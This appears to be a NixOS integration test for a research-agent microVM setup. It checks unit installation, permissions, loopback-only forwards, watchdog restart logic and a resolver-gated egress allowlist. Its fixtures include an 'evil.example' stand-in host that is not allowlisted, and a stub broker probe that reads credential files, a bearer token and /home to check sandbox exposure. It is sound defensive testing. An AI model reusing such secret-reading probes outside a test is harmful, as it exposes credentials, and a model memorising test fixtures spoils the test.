# vm-microvm: research-agent microvm unit installation + agenix wiring.
#
# Asserts:
#   - install-microvm-research-agent.service exists and runs
#   - microvm@research-agent.service template lands in /etc/systemd/system
#   - /var/lib/research-agent/vm-ssh (host-side persisted ssh-host-keys
#     share) is created via systemd.tmpfiles, owner root mode 700
#   - /var/lib/research-agent/tool-cache/{prv,bolagsverket} (persistent
#     jail tool-cache share) created via systemd.tmpfiles, 0777 jonathan
#   - the guest's egress policy AT RUNTIME (nodes `agent` + `upstream`):
#     the agent node imports the very module the guest imports
#     (modules/nixos/research-agent-egress.nix) and resolves through a
#     fake upstream that serves api.ebay.com's real CNAME-chain shape
#     onto an "edge" address the test rotates. Asserted: a freshly
#     rotated address is connectable as soon as the agent resolves it;
#     an address the resolver never handed out is not, even for an
#     allowlisted name; an unlisted name (A, AAAA, PTR) is answered
#     NXDOMAIN by the agent's own resolver and the upstream never sees
#     the query (no DNS-label exfiltration); no guest process but
#     dnsmasq can query the upstream directly.
#
# Nested-VM gate: starting microvm@research-agent.service would require
# nested KVM in the outer test QEMU. Some CI / dev hosts don't expose
# /dev/kvm to nested guests, so this lane asserts that the module
# evaluates and its systemd unit landed. Full boot+ssh+egress smoke
# lives in interactive `nix run .#feature-vm` per the SessionStart
# HARD RULE.
#
# Run: nix build .#checks.x86_64-linux.vm-microvm -L
{ pkgs, inputs }:

let
  lib = pkgs.lib;

  # The real scraper's /health fields that the roll reads: `status` and
  # the two idle counters (research-agent scraper/server.py, read from the
  # pinned source at eval time). The fake scraper below reports exactly
  # these names, so the drained-roll subtests hold the roll to the real
  # contract. Root cause this pins: the fake once said `sessions`,
  # agreeing with a roll that read `.sessions` while the real scraper
  # says `open_sessions` — vm-microvm stayed green while the real scraper
  # could never be rolled. (`stale` is no longer read: a guest's code is
  # its pinned share source, so `current != booted` is the only trigger.)
  scraperHealthSrc = builtins.readFile "${inputs.researchAgentNew}/scraper/server.py";
  # EVERY /health field the roll reads (research-vm-roll.nix: the idle
  # verdict reads the two counters, ready() `.status == "ok"`), searched
  # in the /health handler's own block only: `"status": ` occurs in every
  # handler, so a whole-file search would pin nothing for it.
  healthBlock =
    let parts = lib.splitString "self.path == \"/health\":" scraperHealthSrc;
    in if lib.length parts < 2 then "" else lib.head (lib.splitString "return" (lib.elemAt parts 1));
  statusKey = "status";
  openSessionsKey = "open_sessions";
  pendingArtifactsKey = "pending_artifacts";
  healthPins = [
    "\"${statusKey}\": \"ok\""
    "\"${openSessionsKey}\": "
    "\"${pendingArtifactsKey}\": "
  ];
  healthMissing = lib.filter (p: !lib.hasInfix p healthBlock) healthPins;

  # Stand-in for research-agent's broker/server.py (that code lives in the
  # research-agent repo and has its own hermetic suite; the real one runs
  # in vm-egress-switchover). It exercises the UNIT, not the broker:
  # serves both inherited sockets and reports what the sandboxed process
  # can see and reach, so the lane proves the sandbox does not break what
  # the real broker needs (credentials, code dirs, scraper bearer,
  # curl_cffi upstream calls, host :8123, a persistent state dir) and does
  # hide what it must not see. It follows the real broker's reload
  # contract (§12.2): GET /admin/health reports `code_root`, the
  # realpath of $RESEARCH_BROKER_CODE_ROOT it was started with; on SIGHUP
  # it compares realpath($RESEARCH_BROKER_CODE_LINK) with it: equal →
  # keeps serving (a no-op, recorded in $STATE_DIRECTORY/reloads);
  # different → exits 0 (handover: the next connection re-activates the
  # unit). Every start is appended to $STATE_DIRECTORY/starts.
  stubBroker = pkgs.writeText "stub-broker-server.py" ''
    import json, os, signal, socket, sys, threading
    from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
    from urllib.parse import parse_qs, urlparse

    ROOT = os.path.realpath(os.environ["RESEARCH_BROKER_CODE_ROOT"])
    LINK = os.environ["RESEARCH_BROKER_CODE_LINK"]
    STATE = os.environ["STATE_DIRECTORY"]
    with open(os.path.join(STATE, "starts"), "a") as f:
        f.write(ROOT + "\n")


    def attempt(fn):
        try:
            return ["ok", fn()]
        except Exception as e:
            return ["err", type(e).__name__]


    def http_get(url):
        from curl_cffi import requests
        return requests.get(url, timeout=10).status_code


    def write_code():
        with open("/run/rb/broker/x", "w") as f:
            f.write("x")


    def probe(listener, query):
        cdir = os.environ["CREDENTIALS_DIRECTORY"]
        out = {
            "listener": listener,
            "fdnames": os.environ.get("LISTEN_FDNAMES", ""),
            "uid": os.getuid(),
            "creds": {n: open(os.path.join(cdir, n)).read() for n in os.listdir(cdir)},
            "env_has_fake": any("FAKE-" in v for v in os.environ.values()),
            "home": attempt(lambda: sorted(os.listdir("/home"))),
            "write_code": attempt(write_code),
            "scraper_code": attempt(lambda: os.path.isdir("/run/rb/scraper")),
            "scraper_token": attempt(lambda: len(open("/var/lib/scraper-bearer/token").read()) > 0),
            "loopback_scraper": attempt(lambda: http_get("http://127.0.0.1:8123/")),
            "state_mode": oct(os.stat(STATE).st_mode & 0o777),
        }
        if "up" in query:
            out["upstream"] = attempt(lambda: http_get(query["up"][0]))
        return out


    class Handler(BaseHTTPRequestHandler):
        def address_string(self):
            return "peer"

        def do_GET(self):
            url = urlparse(self.path)
            if url.path == "/v1/health":
                body = b"ok"
            elif url.path == "/admin/health" and self.server.fdname == "admin":
                body = json.dumps({"code_root": ROOT}).encode()
            elif url.path == "/probe":
                body = json.dumps(probe(self.server.fdname, parse_qs(url.query))).encode()
            else:
                self.send_error(404)
                return
            self.send_response(200)
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)


    def on_hup(*_):
        try:
            now = os.path.realpath(LINK, strict=True)
        except OSError:
            now = "unresolvable"
        with open(os.path.join(STATE, "reloads"), "a") as f:
            f.write(("noop " if now == ROOT else "exit ") + now + "\n")
        if now != ROOT:
            os._exit(0)


    signal.signal(signal.SIGHUP, on_hup)
    assert int(os.environ["LISTEN_PID"]) == os.getpid()
    names = os.environ["LISTEN_FDNAMES"].split(":")
    threads = []
    for i in range(int(os.environ["LISTEN_FDS"])):
        srv = ThreadingHTTPServer(("127.0.0.1", 0), Handler, bind_and_activate=False)
        srv.socket.close()
        srv.socket = socket.socket(fileno=3 + i)
        srv.fdname = names[i]
        t = threading.Thread(target=srv.serve_forever)
        t.start()
        threads.append(t)
    # Main thread idles in pause() so the SIGHUP handler runs promptly.
    while True:
        signal.pause()
  '';

  # This node's research-agent source: the pinned one plus the stub as
  # broker/server.py, so research-broker.nix declares its units (it does
  # only for a source that ships the broker). Everything else reads the
  # same tree: both microVMs' share source, the MCP wrapper.
  stubSrc = pkgs.runCommand "research-agent-src" { } ''
    cp -r ${pkgs.research-agent-mcp.src} "$out"
    chmod -R u+w "$out"
    mkdir -p "$out/broker"
    cp ${stubBroker} "$out/broker/server.py"
  '';
  nodePkgs = pkgs.extend (final: prev: {
    research-agent-mcp = prev.research-agent-mcp.override { src = stubSrc; hasBroker = true; };
  });

  # The scraper microVM, faked for the drained-roll subtests: runs as
  # microvm@scraper's ExecStart (through a runtime drop-in, so the unit
  # stays the real microvm.nix one) and serves GET /health on the hostfwd
  # address with the two idle counters; with ./legacy present it answers
  # like the pre-broker scraper ({"status": "ok"} only), and an instance
  # booted while ./broken exists never answers ok (a guest that does not
  # come back).
  fakeScraperVm = pkgs.writeScript "fake-scraper-vm" ''
    #!${pkgs.python3}/bin/python3
    import json, os, time
    from http.server import BaseHTTPRequestHandler, HTTPServer

    D = "/run/fake-scraper"
    BROKEN = os.path.exists(f"{D}/broken")
    with open(f"{D}/boots", "a") as f:
        f.write(f"{time.time()}\n")


    class H(BaseHTTPRequestHandler):
        def do_GET(self):
            if self.path != "/health" or BROKEN:
                self.send_error(503)
                return
            if os.path.exists(f"{D}/legacy"):
                body = {"${statusKey}": "ok"}
            else:
                body = {"${statusKey}": "ok", **json.load(open(f"{D}/counters.json"))}
            raw = json.dumps(body).encode()
            self.send_response(200)
            self.send_header("Content-Length", str(len(raw)))
            self.end_headers()
            self.wfile.write(raw)

        def log_message(self, *a):
            pass


    HTTPServer(("127.0.0.1", 8123), H).serve_forever()
  '';

  # The research-agent microVM, faked the same way: an sshd on the
  # hostfwd address with the persisted host key, admitting `agent` with
  # the host-to-VM key — what the roll's readiness probe dials.
  fakeResearchVm = pkgs.writeShellScript "fake-research-vm" ''
    echo "$(date +%s)" >> /run/fake-vm/boots
    if [ -e /run/fake-vm/broken ]; then exec sleep infinity; fi
    exec ${pkgs.openssh}/bin/sshd -D -e -f /dev/null \
      -o ListenAddress=127.0.0.1:2223 \
      -o HostKey=/var/lib/research-agent/vm-ssh/ssh_host_ed25519_key \
      -o AuthorizedKeysFile=/run/fake-vm/authorized_keys \
      -o StrictModes=no -o PidFile=none -o UsePAM=yes -o PermitRootLogin=no
  '';

  # Runtime drop-ins that swap ONLY what the lane cannot run (qemu,
  # virtiofsd) for the fakes above; the microvm@ units, their
  # restartTriggers, set-booted and install-microvm stay microvm.nix's.
  fakeVmDropin = exec: pkgs.writeText "fake-vm.conf" ''
    [Service]
    User=root
    Group=root
    Type=simple
    ExecStart=
    ExecStart=${exec}
    ExecStop=
    ExecStartPost=
    ExecStopPost=
  '';
  noopDropin = pkgs.writeText "noop.conf" ''
    [Service]
    Type=oneshot
    RemainAfterExit=yes
    Restart=no
    ExecStart=
    ExecStart=${pkgs.coreutils}/bin/true
    ExecStop=
    ExecStopPost=
  '';
in
assert lib.assertMsg (healthBlock != "" && healthMissing == [ ])
  "vm-microvm: research-agent scraper/server.py's /health handler no longer emits ${lib.concatStringsSep ", " (if healthBlock == "" then [ "(no /health handler found)" ] else healthMissing)}; the fake scraper and the roll must follow the real field names";
pkgs.testers.runNixOSTest {
  name = "vm-microvm";
  skipTypeCheck = true;

  nodes.workstation = { config, ... }: {
    # The primary workstation, as in tests/lib/common.nix (HM included).
    imports = [ (import ./lib/workstation-vm.nix { inherit (inputs) workstation; }) ];

    users.users.jonathan = {
      linger = true;
      initialPassword = lib.mkForce "test";
    };

    virtualisation = {
      memorySize = 4096;
      cores = 2;
      diskSize = 8192;
    };

    # microvm.nix test-mode overrides. The production host config tells
    # microvm.vms.research-agent to virtiofs-share three host dirs that
    # don't exist inside this nested test VM. Without stubs, virtiofsd
    # blocks ~5min waiting for sources and pushes multi-user.target
    # behind its timeout. We also disable the inner VM start: this lane
    # asserts unit *installation*, not boot. Full boot lives in
    # `nix run .#feature-vm`.
    systemd.tmpfiles.rules = [
      "d /home/jonathan/Repos 0755 jonathan users -"
      "d /home/jonathan/Repos/research-agent 0755 jonathan users -"
      "d /home/jonathan/Repos/research-agent/reports 0755 jonathan users -"
    ];
    systemd.services."install-microvm-research-agent".wantedBy =
      lib.mkForce [ ];
    systemd.services."microvm@research-agent".wantedBy = lib.mkForce [ ];
    systemd.services."microvm-virtiofsd@research-agent".wantedBy =
      lib.mkForce [ ];
    # Same stubs for the scraper sibling VM. This lane asserts unit
    # installation only; interactive boot lives in `nix run .#feature-vm`.
    systemd.services."install-microvm-scraper".wantedBy = lib.mkForce [ ];
    systemd.services."microvm@scraper".wantedBy = lib.mkForce [ ];
    systemd.services."microvm-virtiofsd@scraper".wantedBy = lib.mkForce [ ];

    # The stub broker's source (see `stubSrc`) in place of the pinned one.
    nixpkgs.pkgs = lib.mkForce nodePkgs;

    # Drained-roll subtests: the fake research VM's sshd admits `agent`,
    # as the real guest does. And the roll's two clocks, shortened (prod:
    # 300 s scraper cap, 600 s readiness bound) — inputs, not criteria.
    users.users.agent.isNormalUser = true;
    # Store paths the testScript hands to this node. This node sees only
    # its own system closure (virtualisation.additionalPaths did not make
    # them visible), so pull them into it.
    environment.etc."vm-microvm-fixtures".source = pkgs.linkFarmFromDrvs "vm-microvm-fixtures" [
      stubBroker fakeScraperVm fakeResearchVm
      (fakeVmDropin "FAKE") noopDropin pkgs.python3 pkgs.curl
    ];
    researchAgent.roll.scraperQuietSeconds = 10;
    researchAgent.roll.readyTimeoutSeconds = 60;
  };

  # The research-agent guest's egress policy, run for real. Same module
  # the guest imports; only the upstream resolver differs (the guest's is
  # SLIRP's 10.0.2.3). IPv6 off as in the guest.
  nodes.agent = { nodes, pkgs, ... }: {
    imports = [ ../modules/nixos/research-agent-egress.nix ];
    researchAgent.egress.upstreamDns = nodes.upstream.networking.primaryIPAddress;
    networking.enableIPv6 = false;
    environment.systemPackages = [ pkgs.curl pkgs.dig ];
  };

  # The scraper guest's egress policy, run for real: same module the
  # scraper guest imports, on SLIRP's guest address. The API port is open
  # inbound as in the guest, with a stub listener.
  nodes.scraper = { pkgs, ... }: {
    imports = [ ../modules/nixos/scraper-egress.nix ];
    networking.enableIPv6 = false;
    networking.interfaces.eth1.ipv4.addresses = lib.mkAfter [
      { address = "10.0.2.15"; prefixLength = 24; }
      { address = "203.0.113.20"; prefixLength = 24; }
    ];
    networking.firewall.allowedTCPPorts = [ 8000 ];
    environment.systemPackages = [ pkgs.curl pkgs.dig ];
    systemd.services.fake-scraper-api = {
      wantedBy = [ "multi-user.target" ];
      script = ''
        mkdir -p /srv/api && echo api-ok > /srv/api/index.html
        exec ${pkgs.python3}/bin/python3 -m http.server 8000 --bind 0.0.0.0 --directory /srv/api
      '';
    };
  };

  # Stands in for "the internet": an authoritative-enough resolver plus a
  # TCP :443 listener on several addresses. api.ebay.com is served with
  # its real shape — a CNAME chain whose final A record (the Akamai edge)
  # the test rewrites to simulate rotation. evil.example is not on the
  # allowlist. Plain HTTP on :443 is enough: the guest rule is
  # `tcp dport 443`, TLS is irrelevant to the firewall. log-queries is
  # the witness for "the upstream never saw it".
  nodes.upstream = { pkgs, ... }: {
    networking.firewall.enable = false;
    environment.systemPackages = [ pkgs.dig ];
    networking.interfaces.eth1.ipv4.addresses = lib.mkAfter ((map
      (n: { address = "192.168.1.${toString n}"; prefixLength = 24; })
      [ 10 11 12 13 14 ])
      # For node `scraper`: SLIRP's host gateway (= host loopback in prod)
      # and DNS, plus an address outside every private range standing in
      # for "a public web server".
      ++ [
        { address = "10.0.2.2"; prefixLength = 24; }
        { address = "10.0.2.3"; prefixLength = 24; }
        { address = "203.0.113.10"; prefixLength = 24; }
      ]);
    services.dnsmasq = {
      enable = true;
      resolveLocalQueries = false;
      settings = {
        no-resolv = true;
        no-hosts = true;
        addn-hosts = "/run/fake-dns/hosts";
        cname = [
          "api.ebay.com,global-api.ebaycdn.net"
          "global-api.ebaycdn.net,ebay-edge.akamaiedge.net"
        ];
        local-ttl = 1;
        log-queries = true;
      };
    };
    systemd.tmpfiles.rules = [ "d /run/fake-dns 0755 root root -" ];
    systemd.services.dnsmasq.preStart = lib.mkBefore ''
      printf '192.168.1.10 ebay-edge.akamaiedge.net\n192.168.1.12 evil.example\n192.168.1.14 api.exa.ai\n' \
        > /run/fake-dns/hosts
    '';
    systemd.services.fake-cdn = {
      wantedBy = [ "multi-user.target" ];
      script = ''
        mkdir -p /srv/cdn && echo ok > /srv/cdn/index.html
        exec ${pkgs.python3}/bin/python3 -m http.server 443 --bind 0.0.0.0 --directory /srv/cdn
      '';
    };
  };

  testScript = { nodes, ... }: ''
    workstation.wait_for_unit("multi-user.target")

    # microvm.nix install-microvm-<name> oneshot exists and runs cleanly.
    # We disabled `wantedBy = [ multi-user.target ]` in the test
    # overrides, so trigger it explicitly to materialize the per-VM
    # files under /var/lib/microvms/<name>.
    workstation.succeed("systemctl start install-microvm-research-agent.service")
    workstation.succeed("test -d /var/lib/microvms/research-agent")
    workstation.succeed(
        "systemctl cat microvm@research-agent.service "
        "| grep -q 'Description='"
    )

    # The generated qemu runner must never pass exactly -m 2048: qemu's
    # microvm machine serves a corrupt DSDT when guest RAM ends exactly
    # at the 2 GiB boundary (microvm-nix/microvm.nix#171) and the guest
    # wedges pre-init, pinning a host core. Assert on the materialized
    # runner — the artifact qemu actually execs — not on the .nix source.
    workstation.fail(
        "grep -qE -- '-m 2048( |$)' "
        "/var/lib/microvms/research-agent/current/bin/microvm-run"
    )

    # Both guests' /workspace is the source the host server is built from,
    # read off the virtiofsd launcher the runner execs. The share drops the
    # path's store context, so assert it is still in the system closure (a
    # test VM sees the whole build-host store, so `test -f` cannot tell).
    def workspace_source(vm):
        conf = workstation.succeed(
            f"grep -o -- '--configuration [^ ]*' /var/lib/microvms/{vm}/current/bin/virtiofsd-run"
        ).split()[1]
        launcher = workstation.succeed(
            f"grep -A1 '^\\[program:virtiofsd-workspace\\]' {conf} | sed -n 's/^command=//p'"
        ).strip()
        return workstation.succeed(
            f"sed -n 's/.*--shared-dir=\\([^ ]*\\).*/\\1/p' {launcher}"
        ).strip()

    pinned = "${nodePkgs.research-agent-mcp.src}"
    # The scraper (chromium, open egress) gets only the scraper/ subdir
    # (scraper-microvm.nix, security review B1).
    for vm, share, needed in (("research-agent", pinned, ["scripts/run-agent.sh", "scripts/lib/memguard.sh",
                                                          "agent/CLAUDE.md", "agent/.mcp.json"]),
                              ("scraper", f"{pinned}/scraper", ["server.py"])):
        if vm == "scraper":
            workstation.succeed("systemctl start install-microvm-scraper.service")
        src = workspace_source(vm)
        print(f"[diag] {vm} /workspace source: {src}")
        assert src == share, f"{vm}: /workspace served from {src!r}, expected {share!r}"
        workstation.succeed(f"nix-store -q --requisites /run/current-system | grep -qFx {pinned}")
        for f in needed:
            workstation.succeed(f"test -f {src}/{f}")
        # microvm.nix triggers a restart on the guest toplevel only, which a
        # share-source bump leaves unchanged; the deploy must still restart
        # the VM or it keeps serving the old tree.
        triggers = workstation.succeed(
            f"cat $(systemctl cat microvm@{vm}.service | sed -n 's/^X-Restart-Triggers=//p')"
        )
        assert pinned in triggers, f"{vm}: a source bump would not restart the VM; triggers: {triggers!r}"

    # Persisted vm-ssh state dir must be in place before the VM boots.
    # The host module's systemd.tmpfiles.rules are the load-bearing piece.
    workstation.succeed("test -d /var/lib/research-agent/vm-ssh")
    perms = workstation.succeed(
        "stat -c '%a %U' /var/lib/research-agent/vm-ssh"
    ).strip()
    assert perms == "700 root", (
        f"vm-ssh dir perms expected '700 root', got {perms!r}"
    )

    # Persistent tool-cache dirs (PRV / Bolagsverket SQLite indexes,
    # shared RW into the jail). 0777 is the load-bearing part: writes
    # from inside the bwrap --unshare-user jail arrive as a non-owner
    # uid, so anything tighter breaks index builds (same empirical
    # reason run-agent.sh chmods its report file 666).
    for sub in ["prv", "bolagsverket"]:
        perms = workstation.succeed(
            f"stat -c '%a %U' /var/lib/research-agent/tool-cache/{sub}"
        ).strip()
        assert perms == "777 jonathan", (
            f"tool-cache/{sub} perms expected '777 jonathan', got {perms!r}"
        )

    # Health-check watchdog: the script must defer to operator-stopped
    # state cleanly, and the systemctl-restart command name must appear in the script body (a
    # rename of the microvm unit would silently break the watchdog).
    script_path = workstation.succeed(
        "systemctl cat research-agent-healthcheck.service "
        "| awk -F= '/^ExecStart=/{print $2}' | tr -d '\"'"
    ).strip()
    # Match the literal command issued on restart. --no-block keeps the
    # oneshot bounded (the unit's TimeoutStartSec is 30s); a regression
    # back to synchronous restart would let stuck activations stack
    # behind the 1-min timer.
    workstation.succeed(
        f"grep -q 'systemctl restart --no-block microvm@research-agent.service' {script_path}"
    )
    # Give-up latch: the watchdog must cap fruitless restarts (burst
    # counter + gave-up flag) and write the notification flag file the
    # user-session path unit watches. A regression to restart-forever
    # recreates the 2026-06-05 incident: a boot-wedged guest restart-
    # looped 62×/6h, silently pinning a host core the whole time.
    # Probe MUST pass `-t ed25519`, matching the guest's own hostKeys.
    # Without it, ssh-keyscan also probes rsa and ecdsa; the guest serves
    # neither, and those attempts hang until -T rather than failing
    # fast, so the probe intermittently fails against a healthy VM.
    # Measured 2026-07-31 on the live host: default scan 12/20 vs 18/20
    # with -t ed25519, driving 35-49 spurious restarts a day (321 in 8
    # days). The flag is derived from the guest's own
    # services.openssh.hostKeys, so this assertion also catches an
    # empty-list regression: the throw at eval time is the primary
    # guard, and `-t <empty> -p` would produce `-t -p 2223` after bash
    # collapses the double space, which ssh-keyscan answers with
    # "Unknown key type '-p'" and every probe fails unconditionally.
    for unit, port in (("research-agent-healthcheck", "2223"),
                       ("scraper-healthcheck", "2225")):
        probe = workstation.succeed(
            f"grep -ho 'ssh-keyscan[^|]*' "
            f"$(systemctl cat {unit}.service | sed -n 's/^ExecStart=//p')"
        )
        assert f"-t ed25519 -p {port}" in probe, (
            f"{unit} must scan only the ed25519 host key its guest serves, got: {probe}"
        )
        assert "-t  -p" not in probe and "-t -p" not in probe, (
            f"{unit} probe has empty -t argument (would fail every probe): {probe}"
        )

    workstation.succeed(f"grep -q 'restart-burst-count' {script_path}")
    workstation.succeed(f"grep -q 'GIVING UP' {script_path}")
    workstation.succeed(
        f"grep -q '/run/microvm-healthcheck-notify/research-agent' {script_path}"
    )
    # Offline gate: probe failures while the HOST is offline must not
    # count toward restarts/give-up (2026-07-07 false "VM DOWN"
    # incident). Precautionary since the guest stopped holding sshd
    # back on DNS; see research-agent-microvm-healthcheck.nix.
    workstation.succeed(f"grep -q 'host is offline' {script_path}")
    workstation.succeed(f"grep -q 'getent ahostsv4' {script_path}")
    # Busy gate: while a research call is dialing the VM the MCP keeps a
    # heartbeat fresh; the watchdog must NOT count a failed probe (and so
    # must not restart) while it's fresh — otherwise it kills the in-flight
    # research call (the 2026-07-30 mid-run-restart failure). Assert the
    # gate is wired and the shared /run dir is jonathan-writable so the
    # MCP can actually touch the heartbeat.
    workstation.succeed(f"grep -q '/run/research-agent/active' {script_path}")
    workstation.succeed(f"grep -q 'a research call is active' {script_path}")
    workstation.succeed("test -d /run/research-agent")
    aperms = workstation.succeed("stat -c '%a %U' /run/research-agent").strip()
    assert aperms == "755 jonathan", (
        f"/run/research-agent perms expected '755 jonathan', got {aperms!r}"
    )
    # Wedge-snapshot instrumentation: before the recovery restart destroys
    # the wedged qemu, the watchdog must capture the guest console (streamed
    # to the journal via the qemu stdio chardev) to a persistent, pruned
    # file — the only window the warm-reboot second-boot failure is still on
    # record. Assert the logic is wired and the persistent dir is root-only.
    workstation.succeed(f"grep -q 'snapshot_console' {script_path}")
    workstation.succeed(f"grep -q 'wedge-logs' {script_path}")
    workstation.succeed(
        f"grep -q 'journalctl -u microvm@research-agent.service' {script_path}"
    )
    workstation.succeed("test -d /var/lib/research-agent/wedge-logs")
    wperms = workstation.succeed(
        "stat -c '%a %U' /var/lib/research-agent/wedge-logs"
    ).strip()
    assert wperms == "700 root", (
        f"wedge-logs dir perms expected '700 root', got {wperms!r}"
    )
    # Notification chain: flag dir exists and is world-readable so the
    # user session can inotify it.
    notify_perms = workstation.succeed(
        "stat -c '%a %U' /run/microvm-healthcheck-notify"
    ).strip()
    assert notify_perms == "755 root", (
        f"notify flag dir perms expected '755 root', got {notify_perms!r}"
    )
    # Probe should treat operator-stopped microvm as a no-op (exit 0
    # silently) — otherwise an admin `systemctl stop microvm@...` would
    # be fought by the watchdog. The microvm unit is stopped in this
    # test (wantedBy mkForce []), so a fresh run must exit 0.
    workstation.succeed("systemctl start research-agent-healthcheck.service")

    # Count-file corruption MUST NOT brick the watchdog. Under `set -u`
    # without sanitization, non-numeric input would crash the
    # arithmetic and leave the script aborting forever each tick.
    # read_int must clamp garbage back to 0.
    workstation.succeed(
        "mkdir -p /run/research-agent-healthcheck "
        "&& printf 'abc\\n0\\n5garbage' > /run/research-agent-healthcheck/fail-count"
    )
    workstation.succeed("systemctl start research-agent-healthcheck.service")
    # Service must reach 'inactive' (oneshot exited 0), not 'failed'.
    rc = workstation.succeed(
        "systemctl is-failed research-agent-healthcheck.service || true"
    ).strip()
    assert rc != "failed", (
        f"watchdog must survive corrupted state file; got is-failed={rc!r}"
    )

    # ---------------------------------------------------------------
    # scraper microvm — same shape of assertions as research-agent,
    # plus the bearer-token init service that gates both VMs.
    # ---------------------------------------------------------------
    workstation.succeed("systemctl start install-microvm-scraper.service")
    workstation.succeed("test -d /var/lib/microvms/scraper")

    # Every host forward of both VMs binds host loopback, never 0.0.0.0.
    # QEMU reads `hostfwd=tcp::P-:G` (empty address, microvm.nix's
    # default) as "all interfaces", which left the scraper API, both
    # sshds and through them the guests reachable from the LAN with only
    # the host firewall in the way. Asserted on the runner qemu execs.
    for vm, fwds in (("research-agent", ["2223-:22"]),
                     ("scraper", ["2225-:22", "8123-:8000"])):
        runner = f"/var/lib/microvms/{vm}/current/bin/microvm-run"
        found = workstation.succeed(f"grep -oE 'hostfwd=tcp:[^,]*' {runner} | sort -u").split()
        print(f"[diag] {vm} hostfwds: {found}")
        assert sorted(found) == sorted(f"hostfwd=tcp:127.0.0.1:{f}" for f in fwds), (
            f"{vm}: expected loopback-only hostfwds for {fwds}, got {found}"
        )
    workstation.succeed(
        "systemctl cat microvm@scraper.service | grep -q 'Description='"
    )

    # Persisted scraper state dirs must be in place before the VM boots.
    workstation.succeed("test -d /var/lib/scraper/vm-ssh")
    perms = workstation.succeed(
        "stat -c '%a %U' /var/lib/scraper/vm-ssh"
    ).strip()
    assert perms == "700 root", (
        f"scraper vm-ssh dir perms expected '700 root', got {perms!r}"
    )

    # Bearer-token init service must exist and produce a token file when
    # invoked. The token is regenerated on every boot; consumers read it
    # via virtiofs on demand, so rotation = a single `systemctl restart`.
    workstation.succeed("test -d /var/lib/scraper-bearer")
    perms = workstation.succeed(
        "stat -c '%a %U' /var/lib/scraper-bearer"
    ).strip()
    assert perms == "755 root", (
        f"scraper-bearer dir perms expected '755 root', got {perms!r}"
    )
    workstation.succeed("systemctl start scraper-bearer-init.service")
    workstation.succeed("test -s /var/lib/scraper-bearer/token")
    token_perms = workstation.succeed(
        "stat -c '%a %U' /var/lib/scraper-bearer/token"
    ).strip()
    assert token_perms == "444 root", (
        f"scraper token file perms expected '444 root', got {token_perms!r}"
    )
    # Token shape: base64url, ~43 ASCII chars, no '=' / '+' / '/'.
    token_body = workstation.succeed(
        "cat /var/lib/scraper-bearer/token"
    ).strip()
    assert len(token_body) >= 32, (
        f"scraper token too short: got {len(token_body)} chars"
    )
    assert all(
        c.isalnum() or c in "-_" for c in token_body
    ), f"scraper token contains non-base64url chars: {token_body!r}"

    # Research-agent ↔ scraper egress allow rule is structurally inside
    # the guest VM's nftables ruleset, not visible from this outer test
    # node. The interactive `nix run .#feature-vm` lane covers end-to-end
    # reachability (render_shim posting to the scraper); skip a brittle
    # grep here.

    # ---------------------------------------------------------------
    # scraper healthcheck — mirror of research-agent watchdog.
    # ---------------------------------------------------------------
    scraper_script = workstation.succeed(
        "systemctl cat scraper-healthcheck.service "
        "| awk -F= '/^ExecStart=/{print $2}' | tr -d '\"'"
    ).strip()
    # Must restart the scraper unit (not research-agent's) on persistent
    # failure. A rename of the microvm unit would silently break this.
    workstation.succeed(
        f"grep -q 'systemctl restart --no-block microvm@scraper.service' {scraper_script}"
    )
    # Give-up latch + notify chain — mirror of the research-agent
    # assertions above.
    workstation.succeed(f"grep -q 'restart-burst-count' {scraper_script}")
    workstation.succeed(f"grep -q 'GIVING UP' {scraper_script}")
    workstation.succeed(
        f"grep -q '/run/microvm-healthcheck-notify/scraper' {scraper_script}"
    )
    # Probe operator-stopped microvm as a no-op (the scraper unit is
    # stopped in this test via wantedBy mkForce []), exit 0 silently.
    workstation.succeed("systemctl start scraper-healthcheck.service")
    rc = workstation.succeed(
        "systemctl is-failed scraper-healthcheck.service || true"
    ).strip()
    assert rc != "failed", (
        f"scraper watchdog must survive operator-stopped VM; got is-failed={rc!r}"
    )
    # Corrupted state file must NOT brick the watchdog (read_int clamp).
    workstation.succeed(
        "mkdir -p /run/scraper-healthcheck "
        "&& printf 'abc\\n0\\n5garbage' > /run/scraper-healthcheck/fail-count"
    )
    workstation.succeed("systemctl start scraper-healthcheck.service")
    rc = workstation.succeed(
        "systemctl is-failed scraper-healthcheck.service || true"
    ).strip()
    assert rc != "failed", (
        f"scraper watchdog must survive corrupted state; got is-failed={rc!r}"
    )

    # ---------------------------------------------------------------
    # research-agent guest egress, at runtime (nodes agent + upstream).
    # ---------------------------------------------------------------
    upstream.start()
    agent.start()
    upstream.wait_for_unit("dnsmasq.service")
    upstream.wait_for_unit("fake-cdn.service")
    upstream.wait_for_open_port(443)
    agent.wait_for_unit("multi-user.target")
    agent.wait_for_unit("dnsmasq.service")
    agent.wait_for_unit("systemd-resolved.service")

    def set_edge(ip):
        # Rotate api.ebay.com's final A record, as Akamai does every few
        # seconds. local-ttl=1 + no caching on the agent side means the
        # next lookup sees it; sleep past the TTL anyway.
        upstream.succeed(
            f"printf '{ip} ebay-edge.akamaiedge.net\\n192.168.1.12 evil.example\\n192.168.1.14 api.exa.ai\\n' "
            "> /run/fake-dns/hosts && systemctl reload dnsmasq.service"
        )
        agent.sleep(2)

    def connect(name, extra=""):
        # %{remote_ip}: which address the agent actually reached.
        return agent.succeed(
            f"curl -sS -m 5 -o /dev/null -w '%{{remote_ip}}' {extra} http://{name}:443/"
        ).strip()

    def egress_set():
        return agent.succeed("nft list set inet filter research_allowed")

    # Nothing has been resolved yet, so nothing is allowed yet.
    print("[diag] set at boot:\n" + egress_set())
    assert "192.168.1." not in egress_set(), "egress set must start empty"

    # 1. Allowlisted name behind a CNAME chain: reachable, via the edge.
    ip = connect("api.ebay.com")
    assert ip == "192.168.1.10", f"expected edge 192.168.1.10, reached {ip!r}"

    # 2. The edge rotates to an address nobody has seen before. The
    #    boot-time/10-min-refresh design failed exactly here.
    set_edge("192.168.1.11")
    ip = connect("api.ebay.com")
    assert ip == "192.168.1.11", f"rotated edge not reached, got {ip!r}"

    # 3. Rotate again, but connect to the new address WITHOUT asking the
    #    resolver: allowlisted name or not, an address the resolver never
    #    handed out stays closed. Then resolve normally: open.
    set_edge("192.168.1.13")
    agent.fail(
        "curl -sS -m 5 -o /dev/null --resolve api.ebay.com:443:192.168.1.13 "
        "http://api.ebay.com:443/"
    )
    ip = connect("api.ebay.com")
    assert ip == "192.168.1.13", f"edge not opened by resolution, got {ip!r}"

